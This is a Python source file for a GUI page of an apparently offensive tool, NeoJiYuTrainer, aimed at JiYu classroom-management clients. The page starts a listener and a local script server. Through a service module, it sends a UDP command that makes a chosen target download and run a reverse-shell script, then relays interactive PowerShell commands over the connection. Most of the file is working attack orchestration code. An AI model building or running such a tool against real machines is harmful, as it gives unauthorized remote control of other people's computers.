# SPDX-License-Identifier: GPL-3.0-or-later
"""反弹终端页：本机监听，让目标主动连回来形成一条可交互的命令行。"""

from contextlib import suppress

from PySide6.QtCore import Qt, QTimer
from PySide6.QtGui import QTextCursor
from PySide6.QtWidgets import QHBoxLayout, QSizePolicy
from qfluentwidgets import (
    BodyLabel,
    CaptionLabel,
    LineEdit,
    PlainTextEdit,
    PushButton,
    qconfig,
)
from qfluentwidgets import FluentIcon as FIF

import NeoJiYuTrainer.Features.Shell.Service as shell_service
from NeoJiYuTrainer.System.Net.Targets import get_ip
from NeoJiYuTrainerUI.Gui.Theme import (
    apply_text_color,
    apply_tone,
    monospace_font,
    refresh_tone,
)
from NeoJiYuTrainerUI.Gui.Widgets.Common import (
    SectionCard,
    TargetControls,
    page_heading,
)
from NeoJiYuTrainerUI.Gui.Widgets.Page import Page

# 轮询间隔：既不会让输出看起来一顿一顿，也不至于空转占满 CPU。
POLL_INTERVAL = 120
# 控制台最小高度：窗口再矮也留出能看清几行输出的空间。
CONSOLE_MIN_HEIGHT = 260


class ShellPage(Page):
    """监听目标回连并提供交互式命令行。

    远端只执行一条很短的下载命令，真正的反弹脚本由本机 HTTP 服务提供，
    因此不需要在目标上留文件，也不依赖任何第三方短链。目标与其他远程
    攻击页面共用，本机地址与监听端口由程序自动选择，页面上不再重复填写。
    """

    def __init__(self, state, logs, parent=None):
        super().__init__("shell", parent)
        self.state = state
        self.logs = logs
        self.server = None
        # 记录上一次的连接状态与来源，只在状态变化时写日志。
        self._connected = False
        self._address = ""
        self._cached_target = None
        self._cached_callback = ""
        page_heading(self.vbox, "反弹终端")

        # 目标与端口来自重放攻击共用的连接状态，和其它页面保持一致。
        self.target_card = SectionCard(self)
        self.target_card.setSizePolicy(QSizePolicy.Preferred, QSizePolicy.Fixed)
        self.targets = TargetControls(state, self.target_card, show_round_options=False)
        self.target_card.body.addWidget(self.targets)
        self.vbox.addWidget(self.target_card)

        self.terminal_card = SectionCard(self, spacing=10)
        toolbar = QHBoxLayout()
        toolbar.setSpacing(8)
        toolbar.addWidget(
            apply_text_color(BodyLabel("终端会话", self.terminal_card), "primary")
        )
        toolbar.addStretch()
        self.listen_button = PushButton(FIF.CONNECT, "开始监听", self.terminal_card)
        self.listen_button.setMinimumHeight(34)
        self.listen_button.clicked.connect(self.toggle_listen)
        toolbar.addWidget(self.listen_button)
        self.link_button = PushButton(FIF.SEND, "发送连接命令", self.terminal_card)
        self.link_button.setMinimumHeight(34)
        self.link_button.clicked.connect(self.send_connect_command)
        toolbar.addWidget(self.link_button)
        self.terminal_card.body.addLayout(toolbar)

        self.status = CaptionLabel("未监听", self.terminal_card)
        self._status_tone = "neutral"
        apply_tone(self.status, self._status_tone)
        qconfig.themeChanged.connect(self._refresh_theme_tones)
        self.status.setWordWrap(True)
        self.terminal_card.body.addWidget(self.status)

        self.console = PlainTextEdit(self.terminal_card)
        self.console.setReadOnly(True)
        self.console.setMinimumHeight(CONSOLE_MIN_HEIGHT)
        self.console.setFont(monospace_font())
        # 长时间会话/递归列目录时限制回滚行数，避免内存与重绘无限增长。
        if hasattr(self.console, "setMaximumBlockCount"):
            self.console.setMaximumBlockCount(5000)
        self.terminal_card.body.addWidget(self.console, 1)

        command_row = QHBoxLayout()
        command_row.setSpacing(8)
        self.command_input = LineEdit(self.terminal_card)
        self.command_input.setFont(monospace_font())
        self.command_input.setPlaceholderText("连接建立后在这里输入命令，回车发送")
        self.command_input.returnPressed.connect(self.send_line)
        command_row.addWidget(self.command_input, 1)
        self.command_button = PushButton(FIF.PLAY, "发送", self.terminal_card)
        self.command_button.clicked.connect(self.send_line)
        command_row.addWidget(self.command_button)
        self.terminal_card.body.addLayout(command_row)
        self.vbox.addWidget(self.terminal_card, 1)

        # 输出由后台线程写入队列，界面按固定节奏取，避免跨线程碰控件。
        self.timer = QTimer(self)
        self.timer.setInterval(POLL_INTERVAL)
        self.timer.timeout.connect(self._poll)
        self._set_command_enabled(False)

    # ---- 目标 -------------------------------------------------------------

    def _single_target(self):
        """解析目标并确认只有一个地址，返回 (host, error)。"""
        value = self.state.values["target"].strip()
        if not value:
            return "", "请先填写目标设备"
        try:
            hosts = get_ip(self.state.resolve_target(value))
        except (OSError, ValueError) as error:
            return "", str(error)
        if len(hosts) != 1:
            return "", "反弹终端一次只能连接一个目标地址"
        return hosts[0], ""

    def udp_port(self):
        """返回共享状态里的学生端 UDP 端口。"""
        return int(self.state.values["port"])

    # ---- 监听与连接 -------------------------------------------------------

    def toggle_listen(self):
        """开始或停止监听。"""
        if self.server is not None:
            self.stop_listen()
            return
        host, error = self._single_target()
        if error:
            self.logs.warning("反弹终端", "无法开始监听", error)
            self._set_status(error, "warning")
            return
        server = shell_service.ShellServer(port=0, local_ip=None, target=host or None)
        try:
            server.start()
        except OSError as error:
            with suppress(Exception):
                server.close()
            self.logs.error("反弹终端", "监听失败", "异常：%s" % error)
            self._set_status("监听失败：%s" % error, "error")
            return
        self.server = server
        self._cached_target = None
        self.listen_button.setText("停止监听")
        self._refresh_status()
        self._append(
            "已在本机 %s:%d 监听，脚本服务端口 %d\n"
            % (server.callback_host(), server.port, server.http_port)
        )
        self.timer.start()
        self.logs.info(
            "反弹终端",
            "开始监听",
            "TCP 端口：%d；脚本服务端口：%d；本机地址：%s"
            % (server.port, server.http_port, server.callback_host()),
        )

    def stop_listen(self):
        """断开目标并停止监听。"""
        if self.server is None:
            return
        port = self.server.port
        self.server.close()
        self.server = None
        self._cached_target = None
        self._connected = False
        self._address = ""
        self.timer.stop()
        self.listen_button.setText("开始监听")
        self._set_status("未监听")
        self._set_command_enabled(False)
        self.logs.info("反弹终端", "停止监听", "TCP 端口：%d" % port)

    def send_connect_command(self):
        """把下载并执行反弹脚本的命令发给目标。"""
        if self.server is None:
            self.logs.warning("反弹终端", "发送连接命令失败", "尚未开始监听")
            self._set_status("请先开始监听", "warning")
            return
        host, error = self._single_target()
        if error:
            self.logs.warning("反弹终端", "发送连接命令失败", error)
            self.targets.target_input.setError(True)
            self.targets.target_input.segments[-1].setFocus()
            self._set_status(error, "warning")
            return
        # 目标可能刚被改过，让回调地址按新目标重新挑选出口网卡。
        self.server.target = host
        try:
            command = self.server.command()
        except (OSError, ValueError) as error:
            self.logs.warning("反弹终端", "生成连接命令失败", str(error))
            self._set_status(str(error), "error")
            return
        try:
            sent = shell_service.send_command(host, command, port=self.udp_port())
        except (OSError, ValueError) as error:
            self.logs.error(
                "反弹终端", "连接命令发送失败", "目标：%s；异常：%s" % (host, error)
            )
            self._set_status("发送失败：%s" % error, "error")
            return
        self._set_status("已向 %s 发送连接命令，等待回连" % host)
        self._append("→ %s 已发送连接命令（%d 字节）\n" % (host, sent))
        self.logs.info(
            "反弹终端",
            "发送连接命令",
            "目标：%s；学生端端口：%d；命令长度：%d 字节"
            % (host, self.udp_port(), sent),
        )

    def send_line(self):
        """把输入框里的一行命令发给目标。"""
        if self.server is None:
            return
        text = self.command_input.text()
        if not text.strip():
            return
        if not self.server.send(text):
            self.logs.warning("反弹终端", "命令未发送", "目标尚未连回或发送失败")
            self._set_status("目标尚未连回，命令没有发出", "warning")
            return
        self._append("PS> %s\n" % text)
        self.command_input.clear()
        self.logs.debug(
            "反弹终端",
            "发送命令",
            "地址：%s；命令长度：%d" % (self.server.address, len(text)),
        )

    def _callback_host(self):
        """缓存目标对应的本机回连地址，避免 120ms 轮询反复探测网卡。"""
        raw = self.state.values.get("target", "").strip()
        key = (raw, self.state.resolve_target(raw) if raw else "")
        if key != self._cached_target:
            host = self._single_target()[0] if raw else ""
            self._cached_target = key
            self._cached_callback = self.server.callback_host(host or None)
        return self._cached_callback

    def _refresh_status(self):
        """按监听与连接状态写一行摘要；文本没变时不触发重绘。"""
        if self.server is None:
            text, tone = "未监听", "neutral"
        elif self.server.connected:
            text, tone = "已连接 %s" % self.server.address, "ok"
        else:
            text = "监听 0.0.0.0:%d，本机地址 %s，等待目标连回" % (
                self.server.port,
                self._callback_host(),
            )
            tone = "neutral"
        self._set_status(text, tone)

    def _set_status(self, text, tone="neutral"):
        """更新状态文字与语义色；文本和语气都没变时跳过重绘。"""
        if text == self.status.text() and tone == self._status_tone:
            return
        self._status_tone = tone
        self.status.setText(text)
        apply_tone(self.status, tone)

    def _refresh_theme_tones(self):
        refresh_tone(self.status)

    def _poll(self):
        """取出后台积攒的输出并刷新状态。"""
        if self.server is None:
            return
        data = self.server.poll()
        if data:
            self._append(data)
        connected = self.server.connected
        if connected != self._connected:
            if connected:
                self.logs.info(
                    "反弹终端", "目标已连回", "来源：%s" % self.server.address
                )
                # 只在连接状态从无到有且页面可见时聚焦一次；轮询不能每 120ms
                # 抢回焦点，否则用户无法编辑目标/端口/轮数或输入中文。
                if self.isVisible():
                    self.command_input.setFocus(Qt.FocusReason.OtherFocusReason)
            else:
                self.logs.warning(
                    "反弹终端", "目标连接断开", "上一次来源：%s" % self._address
                )
            self._connected = connected
            self._address = self.server.address
        self._set_command_enabled(connected)
        self._refresh_status()

    def _append(self, text):
        """把文本追加到输出区并滚到末尾。"""
        self.console.moveCursor(QTextCursor.MoveOperation.End)
        self.console.insertPlainText(text)

    def _set_command_enabled(self, enabled):
        """没有连接时禁用命令输入。"""
        self.command_input.setEnabled(enabled)
        self.command_button.setEnabled(enabled)
